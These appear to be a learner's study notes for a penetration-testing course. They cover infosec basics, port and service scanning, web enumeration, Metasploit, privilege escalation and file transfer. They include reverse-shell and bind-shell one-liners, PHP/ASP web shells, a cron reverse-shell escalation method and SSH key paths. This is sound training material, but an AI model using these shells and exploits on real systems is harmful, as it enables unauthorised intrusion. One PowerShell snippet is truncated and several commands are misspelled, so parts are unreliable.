
# Infosec Overview

Infosec is a vast field. The field has grown and evolved greatly in the last few years.

- Network and Infrastructure Security
- Application Security
- Security Testing
- Systems Auditing
- Business Continuity Planning
- Digital Forensics
- Incident detection and response

Infosec is the practice of protecting data from unauthorized access, changes, unlawful use, disruption, etc.  The core tenets of infosec is information assurance or maintaining the CIA of data and making sure that it is not compromised in any way,

#### Risk Management Process

Data Protection must focus on efficient yet effective policy implementation without negatively affecting an organization's business operations and productivity. To achieve this, organizations must follow a <span style="color:#9fef00">Risk Management Process</span>

| Step                 | Explanation                                                                                                                                                                |
| -------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Identifying the Risk | Identifying risks the business is exposed to, such as legal, regulatory, environmental, market.                                                                            |
| Analyze the Risk     | Analyzing the risks to determine their impact and probability. The risks should be mapped to the organization's various policies, procedures, and business processes.      |
| Evaluate the Risk    | Evaluating ranking and prioritizing risks. Then, the organization must decide to accept (unavoidable), avoid (change plans), control (mitigate), or transfer risk (insure) |
| Dealing with Risk    | Eliminating or containing the risks as best as possible.                                                                                                                   |
| Monitoring Risk      | All risks must be constantly monitored.                                                                                                                                    |

# Getting Started with a Pentest Distro

A <span style="color:#9fef00">hypervisor</span> is a software that allows us to create and run virtual machines (VMs). 

When attacking a single box or client environment, we should have a clear folder structure on our attack machine to save data such as scoping information, enumeration data, evidence of exploitation attempts, sensitive data such as credentials.

```shell-session
fid19@htb[/htb]$ tree Projects/

Projects/
└── Acme Company
    ├── EPT
    │   ├── evidence
    │   │   ├── credentials
    │   │   ├── data
    │   │   └── screenshots
    │   ├── logs
    │   ├── scans
    │   ├── scope
    │   └── tools
    └── IPT
        ├── evidence
        │   ├── credentials
        │   ├── data
        │   └── screenshots
        ├── logs
        ├── scans
        ├── scope
        └── tools
```

# Common Terms

#shell A program that takes input from the user via t he keyboard and passes these commands to the operating system to perform a specific function.

| Shell Type    | Description                                                                                  |
| ------------- | -------------------------------------------------------------------------------------------- |
| Reverse Shell | Initiates a connection back to a #listener on our attack box                                 |
| Bind Shell    | #Binds to a specific port on the target hosts and waits for a connection from our attack box |
| Web shell     | Runs operating system commands via the web browser.                                          |
|               |                                                                                              |

#### Reverse Shell Cheat Sheet https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-reverse-cheatsheet/ #reverse_shell

```bash
bash -c 'bash -i >& /dev/tcp/10.10.10.10/1234 0>&1'

# >: Redirect output

# &: Tell bash we're not redirecting to a file, but to a file sdescriptor or socker.

# /dev/tcp/**/1234: special bash feature that opens up a tcp connection to ip and port

# 0>&1 : Redirect stdin to the place stdout is going.
# THIS IS THE INIPUT REDIRECTION PART
# 0 = stdin (input)
# 1 = stdout (output)
# 2 = stderr (error)

rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.10.10 1234 >/tmp/f


```

```powershell

0..65535|%{0};while(($i = $s.Read($b, 0, $b.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0, $i);$sb = (iex $data 2>&1 | Out-String );$sb2 = $sb + 'PS ' + (pwd).Path + '> ';$sbt = ([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$client.Close()"

```


#### Bind Shell Cheat Sheet https://swisskyrepo.github.io/InternalAllTheThings/cheatsheets/shell-bind-cheatsheet/ #bind_shell

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc -lvp 1234 >/tmp/f
```

```python
python -c 'exec("""import socket as s,subprocess as sp;s1=s.socket(s.AF_INET,s.SOCK_STREAM);s1.setsockopt(s.SOL_SOCKET,s.SO_REUSEADDR, 1);s1.bind(("0.0.0.0",1234));s1.listen(1);c,a=s1.accept();\nwhile True: d=c.recv(1024).decode();p=sp.Popen(d,shell=True,stdout=sp.PIPE,stderr=sp.PIPE,stdin=sp.PIPE);c.sendall(p.stdout.read()+p.stderr.read())""")'
```

```powershell
powershell -NoP -NonI -W Hidden -Exec Bypass -Command $listener = [System.Net.Sockets.TcpListener]1234; $listener.start();$client = $listener.AcceptTcpClient();$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + " ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close();
```


#### Upgrading TTY
Once we connect to a shell through NetCat, we will notice that we can only type commands or backspace, but cannot move the cursor left or right to edit our commands nor can we go up and down to access the command history. To be able do this, we need to upgrade the TTY

```python
python -c 'import pty; pty.spawn("/bin/bash")'
```

After we run this command, we will hit ctrl+z to background our shell

```shell
stty raw -echo
fg
```

We may notice that our shell does not cover the entire terminal. to fix this, we need to figure out a few variables. We can open another terminal window on our system

```shell
echo $TERM

stty size


# We can go bak to our netcat shell and use the following command to correct them

export TERM=xterm-256color
stty rows 67 columns 318

```


#### **WEB SHELL**
A web shell is typically a web script, i.e. PHP or ASPX, that accepts command through HTTP request parameters such as GET or POST, execute it, and print it's output back.

```php
<?php system($_REQUEST["cmd"]) ?>
```

```asp
<% eval request("cmd") %>
```

once we have our web shell, we need to place our web shell script into the remote host's web directory (webroot) to execute the script through the web browser.

| Web Server | Default Webroot        |
| ---------- | ---------------------- |
| Apache     | /var/www/html          |
| Nginx      | /usr/local/nginx/html/ |
| IIS        | C:\inetpub\wwwroot\    |
| XAMPP      | C:\xampp\htdocs\       |

```bash
echo '<?php system($_REQUEST["cmd"]); ?>' > /var/www/html/shell.php
```

Once we write our web shell, we can access it via our browser

```
http://SERVER_IP:PORT/shell.php?cmd=od
```



#port are virtual points where network connections begin and end. Ports are associated with a specific service or process and allow computer differentiate between different traffic type.
There are two categories of ports, Transmission Control Protocol (TCP), and User Datagram Protocol (UDP).

| Unencrypted Port                                                                                        | Application/Services       | Encrypted Port                                                                                            |
| ------------------------------------------------------------------------------------------------------- | -------------------------- | --------------------------------------------------------------------------------------------------------- |
| <span style="color:#9fef00">7</span>                                                                    | Echo                       |                                                                                                           |
| <span style="color:#9fef00">20</span> - data<br><span style="color:#9fef00">21</span> - command control | FTP/FTPS                   | <span style="color:#9fef00">989</span> - data<br><span style="color:#9fef00">990</span> - command control |
| <span style="color:#9fef00">25</span>                                                                   | SMTP/SMTPS                 | <span style="color:#9fef00">465</span>                                                                    |
| <span style="color:#9fef00">80</span>                                                                   | HTTP/HTTPS                 | <span style="color:#9fef00">443</span>                                                                    |
| <span style="color:#9fef00">110</span>                                                                  | POP3/POP3S                 | <span style="color:#9fef00">995</span>                                                                    |
| <span style="color:#9fef00">119</span>                                                                  | NNTP/NNTPS                 | <span style="color:#9fef00">563</span>                                                                    |
| <span style="color:#9fef00">143</span>                                                                  | IMAP/IMAPS                 | <span style="color:#9fef00">993</span>                                                                    |
| <span style="color:#9fef00">23</span>                                                                   | Telnet/SSH\|SCP\|SFTP      | <span style="color:#9fef00">22</span>                                                                     |
| <span style="color:#9fef00">53</span>                                                                   | DNS                        |                                                                                                           |
| <span style="color:#9fef00">67,68</span>                                                                | DHCP/BOOTP                 |                                                                                                           |
| <span style="color:#9fef00">69</span>                                                                   | TFTP                       |                                                                                                           |
| <span style="color:#9fef00">88</span>                                                                   | Kerberos                   |                                                                                                           |
| <span style="color:#9fef00">123</span>                                                                  | NTP                        |                                                                                                           |
| <span style="color:#9fef00">137/139</span>                                                              | NetBiOS                    |                                                                                                           |
| <span style="color:#9fef00">161</span>                                                                  | SNMP                       |                                                                                                           |
| <span style="color:#9fef00">194</span>                                                                  | IRC                        |                                                                                                           |
| <span style="color:#9fef00">389</span>                                                                  | LDAP/LDAP+SSL              | <span style="color:#9fef00">636</span>                                                                    |
| <span style="color:#9fef00">445</span>                                                                  | SMB                        |                                                                                                           |
| <span style="color:#9fef00">464</span>                                                                  | Kerberos password settings |                                                                                                           |
| <span style="color:#9fef00">69</span>                                                                   | TFTP                       |                                                                                                           |
| <span style="color:#9fef00">1720</span>                                                                 | H.323                      |                                                                                                           |
| <span style="color:#9fef00">3389</span>                                                                 | RDP                        |                                                                                                           |
| <span style="color:#9fef00">5060</span>                                                                 | SIP/SIP+TLS                | <span style="color:#9fef00">5061</span>                                                                   |
| <span style="color:#9fef00">135</span>                                                                  | Microsoft RPC              |                                                                                                           |
| <span style="color:#9fef00">546/547</span>                                                              | DHCPv6                     |                                                                                                           |

## Web Server
Many type of vulnerabilities can affect web applications. The table below list the top 10 web app vulnerabilities maintained by the Open Web Application Security Project (OWASP).

| Category                                   | Description                                                                                                                                                                                                                   |
| ------------------------------------------ | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Broken Access Control                      | Restrictions are not appropriately implemented to prevent users from accessing other users accounts, viewing sensitive data, accessing unauthorized functionality, modifying data, etc.                                       |
| Cryptographic Failures                     | Failures related to cryptography which often leads to sensitive data exposure or system compromise                                                                                                                            |
| Injection                                  | User supplied data is not validated, filtered, or sanitized by the application.                                                                                                                                               |
| Insecure Design                            | These issues happen when the application is not designed with security in mind.                                                                                                                                               |
| Security Misconfiguration                  | Missing appropriate security hardening across any part of the application stack, insecure default configuration, open cloud storage, verbose error messages which disclose too much information.                              |
| Vulnerable and Outdated Components         | Using components that are vulnerable, unsupported or out of date.                                                                                                                                                             |
| Identification and Authentication Failures | Authentication-related attacks that target user's identity, authentication, and session management                                                                                                                            |
| Software and Data Integrity Failures       | code and infrastructure that does protect against integrity violations. Example is an application that relies upon plugins , libraries, or modules from untrusted sources, repositories, and CDN                              |
| Security Logging and Monitoring Failures   | Without logging and monitoring, breaches cannot be detected                                                                                                                                                                   |
| Server-Side Request Forgery                | SSRF flaws occur whenever a web application is fetching a remote resource without validating the user-supplied URL. It allows a n attacker to coerce the application to send a crafted request to an unexpected  destination. |

# Service Scanning

## Nmap Scripts

```
locate scripts/citrix
```

The syntax for running an Nmap script is

```
nmap --script <script name> -p<port> <host>
```

**Attacking Network Services**

- Banner Grabbing 
	nmap will attempt to grab the banners if the syntax <span style="color:#9fef00">nmap -sV --script=banner [target] </span> is specified. We can attempt this manually using netcat.
	We can also automate the scan using Nmap's scripting engine: <span style="color:#9fef00">nmap -sV --script=banner -p21 10.10.21.0/24</span>

- SMB 
	Nmap has many scripts for enumerating SMB such as smb-os-discovery.nse, which will interact with the SMB service to extract the reported OS version	
	-	<span style="color:#9fef00">nmap --script=smb-os-discovery.nse -p445 10.10.21.0</span>

- Shares 
	Allow users to share folder and make accessible remotely. **smbclient** can be used to enumerate and interact with the SMB shares. The **-L** flag specifies that we want to retrieve a list of available shares on the remote host, while **-N** suppresses the password prompt
	-	<span style="color:#9fef00">smbclient -N -L \\\\10.129.42.253</span>

- SNMP
	SNMP Community strings provide information and statistics about a router or device, Helping us gain access to it. In SNMP versions 1 and 2c, access i controlled using a plaintext community string, and if we know the name, we can gain access to it. Encryption and authentication were only added in SNMP version 3.
	- <span style="color:#9fef00">snmpwalk -v 2c -c public 10.129.42.253 1.3.6.1.2.1.1.5.0</span>
	**onesixtyone** can be used to brute force the community string names using a dictionary file.

**Scanning with Nmap**

<span style="color:#9fef00">nmap -v -oG -</span>  will output the greppable format to stdout, since no target is specified, the scan will fail.

<span style="color:#9fef00">-oA</span> will output all scan scan formats - XML output | greppable output | text output

## Web Enumeration

### gobuster

It is always worth checking to see if we can uncover any hidden files or directories. 
**Gobuster** is a versatile tool that allows for performing DNS, vhost, and directory brute-forcing.

```shell
gobuster -u http://10.10.10.121/ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```

### DNS Subdomain Enumeration

There also maybe essential resources hosted on subdomains, such as admin panels or applications with additional functionality that could be exploited.

#### Using go buster for DNS enumeration

```shell
## Install SecLists
git clone https://github.com/danielmiessler/SecLists
sudo apt install seclists -y

# Add a DNS server such as 1.1.1.1 to the /etc/resolv.conf

gobuster dns -d inlanefreight.com -w /usr/share/SecLists/Discovery/DNS/namelist.txt
```

## Web Enumeration Tips

#### Banner Grabbing / Web Server Headers
**<span style="color:#9fef00">cURL</span>** to retrieve server header information from the command line. 
<span style="color:#9fef00">EyeWitness</span> can be used to take screenshots of target web applications, fingerprint them, and identify possible default credentials.
<span style="color:#9fef00">Whatweb</span> can extract version of web servers, supporting frameworks, and applications using the cli tool
<span style="color:#9fef00">Robots.txt</span> purpose is to instruct search engine web crawlers such ass Googlebot which resources can and cannot be accessed for indexing.


## Public Exploits

<span style="color:#9fef00">searchsploit</span> - we can use this tool to search for public vulnerabilities/exploits for any application.
```shell
sudo apt install exploitdb -y

searchsploit openssh 7.2
```

We can also use [ExploitDB](https://www.exploit-db.com/) , [Rapid7 DB](https://www.rapid7.com/db/), [Vulnerability Lab](https://www.vulnerability-lab.com/)

### Metasploit
```shell
msfconole

msf6 > search exploit eternalblue

msf6 > use expoit/windows/smb/ms17_010_psexecc

# Before we can run the exploit, we need to configure it's options using the show options command

msf6 > show options

set RHOSTS 10.10.10.40

set LHOST tun0

# using the check command to ensure the server is vulnerable

msf6 > check

msf6 > exploit
```


## Privilege Escalation

### PrivEsc Checklists Resources
- book.hacktricks.xyz
- https://github.com/swisskyrepo/PayloadsAllTheThings

### Enumeration Scripts
- https://github.com/rebootuser/LinEnum.git
- https://github.com/sleventyeleven/linuxprivchecker
- https://github.com/GhostPack/Seatbelt (windows)
- https://github.com/411Hall/JAWS (windows)

### Kernel Exploits
Whenever we encounter a server running an old operating system, we should start by looking for potential kernel vulnerabilities that may exist.

### Vulnerable Software
We should look for public exploits for any installed software, especially if the older versions are in use, containing unpatched vulnerabilities.

### User Privileges
Some of the ways to exploit certain user privileges
- Sudo
- SUID
- Windows Token Privileges

The sudo command in linux allows a user to execute commands as a different user. We can check sudo prileges with the **sudo -l** command.

```shell-session
fid19@htb[/htb]$ sudo -l

    (user : user) NOPASSWD: /bin/echo
```


The NOPASSWD entry shows that the /bin/echo command can be executed without a password.

```shell-session
sudo -U user /bin/echo Hello World!
```

Once we find a particular application we can run with sudo, we can look for ways to exploit it to get a shell as the the root user.
A list of commands and how they can be exploited through sudo.
- https://gtfobins.github.io/

Contains a list of windows applications which we may be able to leverage to perform certain functions
- https://lolbas-project.github.io/#


### Scheduled Tasks

There are two ways to take advantage of scheduled tasks (Windows) or cron jobs (Linux) to escalate our privileges

1. Add new scheduled tasks/cron jobs
2. trick them to execute a malicious software

We can check if we are allowed to add new scheduled tasks (write permissions) in the following directories.

- /etc/crontab
- /etc/cron.d
- /var/spool/cron/crontabs/root

If we can write to a directory called by a cron job, we can write a bash script with a reverse shell command, which should send us a reverse shell when executed.

### SSH Keys 
If we have read access over the .ssh directory for a specific user, we may read their private ssh keys
- /home/user/.ssh/id_rsa
- /root/.ssh/id_rsa

## Transferring Files

#### Using wget

Python HTTP server on our machine and then using wget or cURL to download the file on the remote host.


```shell
fid19@htb[/htb]$ cd /tmp
fid19@htb[/htb]$ python3 -m http.server 8000

Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...

user@remotehost$ wget http://10.10.14.1:8000/linenum.sh


# if the remote server does not have wget, we can use cURL

curl http://10.10.14.1:8000/linenum.sh -o linenum.sh

```

#### Using SCP
```shell
scp linenum.sh user@remotehost:/tmp/linenum.sh
```

#### Using Base64

The remote hosts may have firewall protections that prevent us from downloading a file from our machine. We can use base64 to encode the file.

```shell
base64 shell -w 0

echo f0vMRgAAAAA... <SNIP> ...lyeucSS | base64 -d > shell
```

#### Validating File Transfers

```shell
# to validate the format of a file, we canrun the file command

file shell

# To ensure that we did not mess up the file during the encoding/decoding process, we can check it's md5 hash

# We can go to the remote server and run the same command on the file we transferred

md5sum shell

```



## Starting Out

1. **Vulnerable Machines/Applications**
	- OWASP Juice Shop
	- Metasploitable 2
	- Metasploitable 3
	- DVWA
2. YouTube Channels
	- lppSec
	- VbScrub
	- STOK
	- LiveOverflow
3. Blogs
	- https://0xdf.gitlab.io/
4. Tutorial Websites
	- https://underthewire.tech/wargames
	- https://overthewire.org/wargames/
5. 